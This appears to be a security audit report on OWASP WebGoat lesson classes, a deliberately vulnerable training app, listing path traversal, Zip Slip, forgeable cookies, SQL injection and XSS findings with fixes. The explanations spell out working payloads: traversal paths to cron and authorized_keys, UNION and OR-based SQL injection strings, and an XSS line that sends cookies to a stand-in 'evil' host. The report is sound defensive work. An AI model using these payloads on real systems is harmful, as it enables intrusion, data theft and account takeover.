## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path traversal via unsanitized `fullName` parameter in file upload handler
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39`
- **CWE**: CWE-22
- **Evidence**:
```java
    @PostMapping(
        value = "/PathTraversal/profile-upload",
        consumes = ALL_VALUE,
        produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFile") MultipartFile file,
        @RequestParam(value = "fullName", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName, username);
    }
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is handed straight to `ProfileUploadBase.execute(...)`, which uses it to build the destination path of the uploaded file (i.e. `Paths.get(webGoatHomeDirectory, ..., fullName)`) and writes the attacker-supplied multipart content there. No normalization, canonicalization, or containment check is performed on `fullName` before it is used as a path element, and the parameter is optional (`required = false`), so it can also be omitted to fall back to attacker-influenced defaults. An authenticated user can submit a value such as `../../../../../../tmp/evil.jsp` (or an absolute path on platforms where it is honored) to escape the intended upload directory and write arbitrary files anywhere the application process can write — e.g. dropping a JSP/WAR into the servlet container's webapps directory for remote code execution, overwriting configuration files, or writing to startup locations for privilege escalation. The companion read endpoint `GET /PathTraversal/profile-picture` (line 46) serves files back from the same directory tree, enabling arbitrary file disclosure as well. The fix is to derive the target path only from a server-side constant plus a sanitized base filename (`Path.getFileName()`), then verify the resolved canonical path is contained within the intended upload directory before writing.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile upload allows arbitrary file write (CWE-22)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
      File uploadDirectory = cleanupAndCreateDirectoryForUser(username);

      try {
        var uploadedFile = new File(uploadDirectory, fullName);
        uploadedFile.createNewFile();
        FileCopyUtils.copy(file.getBytes(), uploadedFile);

        if (attemptWasMade(uploadDirectory, uploadedFile)) {
          return solvedIt(uploadedFile);
        }
```
- **Explanation**: `fullName` is attacker-controlled (the uploaded file name / profile name parameter) and is concatenated into a `File` path without any normalization or containment check. A value such as `../../../../../../etc/cron.d/evil` or `../../webapps/ROOT/shell.jsp` escapes `uploadDirectory` and the file is created and written with attacker-supplied content. Critically, the traversal check (`attemptWasMade`) runs **after** the write has already happened, so it only reports the successful attack — it does not prevent it. The impact is arbitrary file creation/overwrite with attacker-controlled content anywhere the application process can write, which on a typical deployment (e.g. writing into a servlet container's webapps directory, cron files, or SSH authorized_keys) leads to remote code execution. The only mitigation would be to canonicalize the target path and verify it is a direct child of `uploadDirectory` *before* writing.

### [MEDIUM] Unvalidated username used in path construction enables recursive deletion of arbitrary directories (CWE-22 / CWE-73)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
  protected File cleanupAndCreateDirectoryForUser(String username) {
    var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
    if (uploadDirectory.exists()) {
      FileSystemUtils.deleteRecursively(uploadDirectory);
    }
    Files.createDirectories(uploadDirectory.toPath());
    return uploadDirectory;
  }
```
- **Explanation**: The `username` value is embedded verbatim into a filesystem path and the resulting directory is recursively deleted with `FileSystemUtils.deleteRecursively`. If the username is not strictly validated (e.g. it is derived from a registration/profile field, an SSO claim, or a header), a value containing `../` sequences — e.g. `../../important-data` — makes the resolved path point outside `webGoatHomeDirectory`, and the application silently wipes that directory tree. This is an arbitrary directory deletion (denial of service / data destruction) primitive. The path should be canonicalized and verified to remain under `webGoatHomeDirectory` before any delete operation.

### [LOW] Profile picture endpoint returns the wrong file, disclosing arbitrary file content as base64 (CWE-200)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:107`
- **CWE**: CWE-200
- **Evidence**:
```java
        return Arrays.stream(profileDirectoryFiles)
            .filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
            .findFirst()
            .map(
                file -> {
                  try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
                    return Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(inputStream));
                  } catch (IOException e) {
                    return defaultImage();
                  }
                })
            .orElse(defaultImage());
```
- **Explanation**: The stream filters for `jpg`/`png` files, but the file actually read is `profileDirectoryFiles[0]` — the first entry of the directory listing, regardless of its name or extension. Any file present in the user's upload directory (including non-image files such as uploaded configuration or credential files, or files placed there via the path-traversal write above) is returned base64-encoded and served with `Content-Type: image/jpeg` to the client. The filter is effectively bypassed, allowing unintended file content to be retrieved through the profile-picture endpoint. The read should use the filtered `file` instead of `profileDirectoryFiles[0]`.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Incomplete blacklist sanitization allows path traversal bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFileFix") MultipartFile file,
        @RequestParam(value = "fullNameFix", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
    }
```
- **Explanation**: The only protection against directory traversal is a single-pass, non-recursive removal of the literal substring `../` from the attacker-controlled `fullNameFix` parameter. This is trivially bypassable:

  * **Nested sequence**: `....//` contains `../` at offset 2; after one replacement the result is `../`, restoring the traversal sequence. Likewise `..././` or `..;/` style payloads depending on the platform.
  * **Alternate separators**: `..\\` (Windows) or mixed `..\/` are never matched by the filter.
  * **Encoding/encoding-agnostic forms**: `%2e%2e%2f`, `..%2f`, or double-encoded variants are not decoded/normalized before the check, so the filter sees a harmless-looking string while the downstream file API resolves the traversal.
  * **Absolute paths**: an absolute path (e.g. `/etc/...` or `C:\...`) contains no `../` at all and passes the filter unchanged; if the base class concatenates it with the target directory (e.g. `new File(directory, fullName + filename)`), an absolute child path can escape the intended directory entirely.

  Because the value is used to build the destination path for the uploaded file, an attacker can write the uploaded content outside the intended profile directory (e.g. overwriting application files, dropping a JSP into a web-accessible directory, or reading/writing arbitrary files as the application user). The correct remediation is to not build paths from user input at all: resolve the target with `Path.normalize()`/`toRealPath()` and verify it stays within the allowed base directory, and to derive the stored filename from a server-generated name rather than `fullName`/`getOriginalFilename()`.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded query string bypass allows reading files outside the intended directory
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```java
 92:     public ResponseEntity<?> getProfilePicture(HttpServletRequest request) {
 93:         var queryParams = request.getQueryString();
 94:         if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
 95:             return ResponseEntity.badRequest()
 96:                 .body("Illegal characters are not allowed in the query params");
 97:         }
 98:         try {
 99:             var id = request.getParameter("id");
100:             var catPicture =
101:                 new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
102: 
103:         if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
104:             return ResponseEntity.ok()
105:                 .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
106:                 .body(FileCopyUtils.copyToByteArray(catPicture));
107:         }
108:         if (catPicture.exists()) {
109:             return ResponseEntity.ok()
110:                 .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
111:                 .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
112:                 .body(Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(catPicture)));
113:         }
```
- **Explanation**: The only protection is a naive string check on `request.getQueryString()`, which returns the **raw, still percent-encoded** query string, while the actual file name is built from `request.getParameter("id")`, which **is** URL-decoded by the servlet container. An attacker therefore bypasses the filter with encoded separators, e.g. `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`. The raw query string contains neither `..` nor `/`, so the check passes, but `getParameter("id")` decodes to `../../path-traversal-secret`, and `new File(catPicturesDirectory, "../../path-traversal-secret.jpg")` resolves outside the `.../PathTraversal/cats` directory. The file is then returned verbatim by the `getName().contains("path-traversal-secret.jpg")` branch (line 103-107), and — because the `exists()` branch at line 108-113 also streams the raw bytes of any existing file base64-encoded — any other `.jpg` file reachable on the filesystem can be exfiltrated as well. The impact is arbitrary file read outside the intended upload directory (the secret file is deliberately placed one level above it, and the whole point of the lesson is that this control is insufficient). The fix is to canonicalize/normalize the path and verify it stays under the base directory (e.g. `Path.normalize()` + `startsWith()`), not to filter raw query strings.

### [MEDIUM] Unauthenticated directory listing disclosure on failed lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-548 / CWE-200
- **Evidence**:
```java
114:         return ResponseEntity.status(HttpStatus.NOT_FOUND)
115:             .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
116:             .body(
117:                 StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
118:                     .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns the full contents of the parent directory as a comma-separated list. Because `id` is attacker-controlled and traversal sequences are not properly blocked (see above), an attacker can make `catPicture.getParentFile()` point at an arbitrary directory (e.g. `id=../../../../etc` → parent `/etc`) and receive a listing of that directory's entries, disclosing filenames and structure of directories that should not be exposed. This also aids further exploitation by revealing candidate file names to target with the traversal read.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [CRITICAL] Zip Slip — arbitrary file write via unvalidated archive entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory / Path Traversal)
- **Evidence**:
```java
        ZipFile zip = new ZipFile(uploadedZipFile.toFile());
        Enumeration<? extends ZipEntry> entries = zip.entries();
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The archive entry name (`e.getName()`) is concatenated into the destination path with no canonicalization or containment check. A malicious ZIP containing an entry named `../../../../../../etc/cron.d/pwn` or `../../../.ssh/authorized_keys` resolves outside `tmpZipDirectory`, and `Files.copy(..., REPLACE_EXISTING)` writes the attacker-controlled content there. This yields arbitrary file write on the server (code execution via cron/systemd/authorized_keys, or overwriting WebGoat's own files), running with the privileges of the application process. The fix is to resolve the target and verify `target.normalize().startsWith(tmpZipDirectory)` (or use `zipFile.toPath()`/`ZipFile` extraction APIs that validate entry names) before writing.

### [HIGH] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22 (Path Traversal) / CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
        var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
        FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled (the multipart `filename` parameter) and is used directly to build the destination path. A request with `filename="../../evil.zip"` resolves outside the temporary directory, so the uploaded archive is written to an arbitrary location on disk (e.g. into the web application directory to plant a JSP/WAR, or into a startup/config directory). The `.zip` suffix check on line 58 does not prevent traversal because the suffix is still `.zip` while the path components preceding it are arbitrary. The filename should be sanitized to a base name (`Path.of(name).getFileName()`) before use.

> Note: this class is an intentionally vulnerable WebGoat teaching lesson, so the findings above are by design for the exercise; the code as written is nonetheless genuinely exploitable if deployed as-is.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable, unsigned authentication cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
      return failed(this)
          .feedback("spoofcookie.cookie-login")
          .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
          .build();
    }
```
```java
        String newCookieValue = EncDec.encode(lowerCasedUsername);
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
```
- **Explanation**: The value stored in the `spoof_auth` cookie is nothing more than a trivially reversible encoding (`EncDec.encode`/`decode`, i.e. Base64) of the username. There is no HMAC/signature, no server-side session identifier, and no server-side secret involved in producing or validating it. Any client can therefore craft the cookie offline — e.g. `spoof_auth=` + Base64("admin") or Base64("tom") — and the server will decode it, look it up in the `users` map, and treat the request as authenticated as that user (`success(this).build()` for `tom`, and the "logged in" branch for any other valid account). The cookie is the sole authentication factor on this endpoint, so the entire authentication scheme is bypassable by anyone who can send an HTTP request with an attacker-chosen cookie, with no credentials required. The fix is to bind the cookie to a server-side session (or sign it with a per-session HMAC over the username plus a random nonce and reject unsigned/expired values).

### [MEDIUM] Authentication cookie set without the HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The session/authentication cookie is created with only `Path` and `Secure` set. Because `HttpOnly` is not enabled, the cookie is readable by client-side JavaScript. Any XSS or injected script in the application (or in a page under the same `/WebGoat` path) can read `document.cookie` and exfiltrate the authentication token, which — combined with the fact that the token is a plain encoded username — allows full impersonation of the victim account. `SameSite` is also not set, leaving the cookie attached to cross-site requests.

### [LOW] Hardcoded user credentials embedded in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and cleartext passwords are hardcoded in the compiled artifact, including the privileged `admin` account and the target account `tom`. Anyone with access to the JAR/class files (or to the source repository) obtains valid credentials for every account, and the passwords are trivially weak (`admin`/`admin`, `webgoat`/`webgoat`), enabling direct credential-based login. Credentials should be sourced from a proper credential store with salted, hashed password verification.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible obfuscation used as the only integrity control for the "signed" cookie (no MAC/keyed hash)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);

  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The scheme is a pure, keyless obfuscation (reverse → hex → base64) with the "secret" material merely *appended* to the plaintext. Anyone who obtains a single encoded cookie can decode it with the public algorithm and read the trailing 10-character `SALT` directly out of the recovered plaintext; from that point they can re-encode any value they like (e.g. another user's name or an admin role) and the server will accept it, because `decode()` performs no authentication/MAC verification at all. There is no keyed hash (HMAC), no signature and no server-side integrity check, so the cookie is fully attacker-forgeable — this is exactly the "spoof the cookie" weakness the lesson demonstrates. The correct fix is to replace this with an HMAC (or a server-side session store) and to verify the MAC before trusting any decoded value.

### [MEDIUM] Missing input validation in `decode()` allows attacker-controlled cookie value to crash the request processing
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:31`
- **CWE**: CWE-20
- **Evidence**:
```java
  public static String decode(final String encodedValue) throws IllegalArgumentException {
    if (encodedValue == null) {
      return null;
    }

    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: `decode()` is fed a client-supplied cookie value. A value that is not valid Base64 makes `Base64.getDecoder().decode()` throw `IllegalArgumentException`; a Base64 value that decodes to non-hex characters makes `Hex.decode()` throw `IllegalArgumentException`; and any decoded payload shorter than `SALT.length()` (10) makes `substring(0, length - 10)` throw `StringIndexOutOfBoundsException`. None of these are caught here, so a trivially malformed cookie (e.g. `Cookie: foo=!!!`) propagates an unchecked exception out of the cookie-parsing path, producing a 500 error / denial of service for that request and polluting logs. The decoder should validate the input (length, charset, hex format) and fail closed with a controlled error instead of throwing runtime exceptions.

### [LOW] Platform-dependent default charset used for Base64 conversion
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:57`
- **CWE**: CWE-838
- **Evidence**:
```java
  private static String base64Encode(final String value) {
    return Base64.getEncoder().encodeToString(value.getBytes());
  }

  private static String base64Decode(final String value) {
    byte[] decoded = Base64.getDecoder().decode(value.getBytes());
    return new String(decoded);
  }
```
- **Explanation**: `getBytes()`/`new String(byte[])` use the JVM default charset while the hex step explicitly uses `StandardCharsets.UTF_8`. On a JVM running with a non-UTF-8 default charset (e.g. `ISO-8859-1` or a legacy Windows codepage) the round-trip can mangle non-ASCII characters, so a legitimately issued cookie may decode to a different value than was encoded, and an attacker can craft byte sequences that decode differently depending on the server's locale. Always specify `StandardCharsets.UTF_8` on both sides.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation of user input into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

return executeSqlInjection(connection, query, usedUnion);
```
```java
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery()` — no `PreparedStatement`/parameter binding and no escaping. An attacker posting `userid_6a=' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` breaks out of the quoted literal and appends an arbitrary UNION query, exfiltrating data from other tables (as the in-code comment `Smith' union select userid,user_name, password,cookie,cookie, cookie,userid from user_system_data --` demonstrates). The `unionQueryChecker` regex is only used to decide which success message to print and provides no protection; stacked statements, `OR '1'='1`, and comment-based truncation are equally possible. Note: this is the intentional payload of the WebGoat SQL-injection training lesson, but the pattern itself is a textbook injectable query and must never be used in production code.

### [MEDIUM] Reflected XSS through echoed query / error output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:105`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this).output(output.toString() + YOUR_QUERY_WAS + query).build();
```
```java
return failed(this).output(sqle.getMessage() + YOUR_QUERY_WAS + query).build();
```
- **Explanation**: The raw attacker-controlled `query` string (which embeds `userid_6a` verbatim) is returned in the response body and in `feedbackArgs`/`output` fields, which the WebGoat UI renders as HTML. Submitting a payload containing `<script>...</script>` or an `onerror` handler therefore results in script execution in the victim's browser session in the context of the application origin, allowing cookie/token theft or CSRF-style actions. The same unescaped reflection occurs on the success path (`.output(" Your query was: " + query)`) and in the exception handler. Output should be HTML-encoded (or rendered as text) before being echoed back.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via string concatenation in `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
  protected AttackResult injectableQueryAvailability(String action) {
    StringBuilder output = new StringBuilder();
    String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The untrusted request parameter `action_string` (bound at line 43 and passed straight through) is concatenated verbatim into a SQL statement that is executed with `Statement.executeQuery()`. No escaping, no `PreparedStatement`, no allow-list validation is applied. An attacker can terminate the `LIKE` literal and inject arbitrary SQL, e.g. `action_string=' OR '1'='1` to dump every row of `access_log` (the returned rows are rendered back into the response via `SqlInjectionLesson8.generateTable(results)`), or use stacked/UNION-based payloads to read other tables and columns of the database (credentials, other users' data). The lesson's own `tableExists()` helper confirms the database is a real, reachable RDBMS (H2/PostgreSQL), so the injection is fully exploitable for data exfiltration and potentially for further impact depending on DB privileges.

### [MEDIUM] Reflected XSS through unescaped SQL exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
          if (tableExists(connection)) {
            return failed(this)
                .output(
                    "<span class='feedback-negative'>"
                        + e.getMessage()
                        + "</span><br>"
                        + output.toString())
                .build();
          } else {
            return success(this).feedback("sql-injection.10.success").build();
          }
        }
      } catch (Exception e) {
        return failed(this)
            .output("<span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The raw JDBC exception message is embedded into an HTML string that is returned as the assignment feedback output and rendered as HTML by the client. Because the exception text typically echoes the malformed query (which contains the attacker-controlled `action_string`), an attacker can inject markup such as `action_string=<script>document.location='//evil/?c='+document.cookie</script>` to break out of the `LIKE` clause, trigger a SQL error, and have the payload reflected unescaped into the page. This yields reflected XSS in the victim's browser, enabling session/token theft or phishing. The same pattern occurs in the generic `catch (Exception e)` block at line 91.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation of `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
...
query.setInt(1, count);
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL statement text, while only `login_count` is bound as a parameter. Because the placeholder is used for `Login_Count` and the `userid` predicate is built by raw concatenation, an attacker can inject arbitrary SQL, e.g. `userid=0 UNION SELECT ...` or `userid=0 OR '1'='1'`, to bypass the row-count check (`results.getRow() >= 6`), enumerate other users' rows from `user_data`, and read arbitrary data from the database (other tables via UNION-based injection). The exception handler at line 100-105 also returns raw `SQLException` messages to the client, enabling error-based extraction of database metadata (table/column names, DBMS version).

### [MEDIUM] Reflected XSS through unescaped user input echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
```java
return failed(this)
    .output(
        sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: The `login_count` and `userid` request parameters are embedded verbatim into the HTML response body (which is rendered as markup by the assignment UI) with no output encoding. An attacker can submit `login_count=<script>...</script>` (or `userid=<img src=x onerror=...>`) and have the payload reflected and executed in the victim's browser when the response is rendered, allowing session/cookie theft or arbitrary actions in the WebGoat origin. The same pattern occurs in the success/failure outputs at lines 82, 89-90, 97 and 104, and the raw `SQLException` message is also reflected unescaped.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via string concatenation in `name` / `auth_tan` parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
...
          Statement statement =
              connection.createStatement(
                  ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE);
          log(connection, query);
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` are taken directly from the HTTP request (`@RequestParam`) and concatenated into a SQL statement executed with a plain `Statement` (no parameters, no escaping). An attacker can submit `name=' OR '1'='1' --` (or a UNION-based payload such as `' UNION SELECT username,password,3,4,5 FROM employees --`) to bypass the `auth_tan` check, dump arbitrary data from the database, and, because the statement is created with `CONCUR_UPDATABLE` and the same connection is reused, potentially modify data. The lesson's own success condition (`results.getRow() > 1`) confirms the injection is exploitable end-to-end. The same tainted query string is also written into the `access_log` table by `log()`, enabling a second injection point (see below).

### [HIGH] Second-order SQL Injection when logging the attacker-controlled query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131`
- **CWE**: CWE-89
- **Evidence**:
```java
    public static void log(Connection connection, String action) {
      action = action.replace('\'', '"');
      ...
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

      try {
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        statement.executeUpdate(logQuery);
```
- **Explanation**: The full attacker-controlled query string is embedded into an `INSERT` statement. The only sanitization is replacing single quotes with double quotes, which does not stop injection: the payload can close the string with a double-quote-free technique or simply inject through the unescaped `name`/`auth_tan` values that contain no single quotes (e.g. `name=x\` or a payload using `\` escaping and comments such as `x\' , (SELECT ...)) -- `), and the `time` value is interpolated as well. Because the statement is executed with `CONCUR_UPDATABLE` on the same connection, an attacker can inject additional SQL statements (stacked queries) to read or modify arbitrary tables such as `access_log` or `employees`.

### [MEDIUM] Reflected XSS through unescaped SQL exception messages rendered as HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:88`
- **CWE**: CWE-79
- **Evidence**:
```java
        } catch (SQLException e) {
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }

      } catch (Exception e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The raw JDBC exception message — which typically echoes the malformed SQL fragment, including the attacker-supplied `name`/`auth_tan` values — is concatenated into an HTML fragment and returned as the response body. There is no HTML escaping, so a payload such as `name=<script>alert(document.cookie)</script>` that triggers a SQL syntax error is reflected verbatim into the page and executed in the victim's browser, enabling session/cookie theft and further attacks against the authenticated user.

### [LOW] Database values rendered into HTML without escaping
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
          }
```
- **Explanation**: Column values pulled from the database are written directly into the generated HTML table with no escaping. Any attacker-controlled data stored in the database (for example via the injection above, or via another application feature that stores user input) is rendered as raw HTML, producing stored XSS in the lesson page.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in `name` / `auth_tan` parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      try (Connection connection = dataSource.getConnection()) {
        ...
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: Both request parameters (`name`, `auth_tan`) are concatenated directly into a SQL statement and executed with `Statement.execute()` (no `PreparedStatement`, no parameter binding, no escaping). An attacker can break out of the quoted literal, e.g. `name = 'x' OR '1'='1` or `auth_tan = '3SL99A' OR 1=1 --`, to read arbitrary data from the database (all columns of `employees`, including `auth_tan` secrets of every user). Because the statement is executed with `CONCUR_UPDATABLE` and `execute()` (not `executeQuery()`), the injected payload can also contain additional statements/side effects that modify data — the endpoint even commits the transaction (`connection.commit()`) when the injected statement raises John’s salary above the previous maximum while keeping the sum of other employees’ salaries unchanged, allowing persistent tampering with the `employees` table (integrity violation, privilege-relevant `auth_tan` values can be rewritten). The same unsanitized input is also logged into the database via `SqlInjectionLesson8.log(connection, queryInjection)`, enabling stored/log injection of arbitrary SQL text. Fix: use `PreparedStatement` with bound parameters for all user-supplied values and never concatenate input into SQL.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

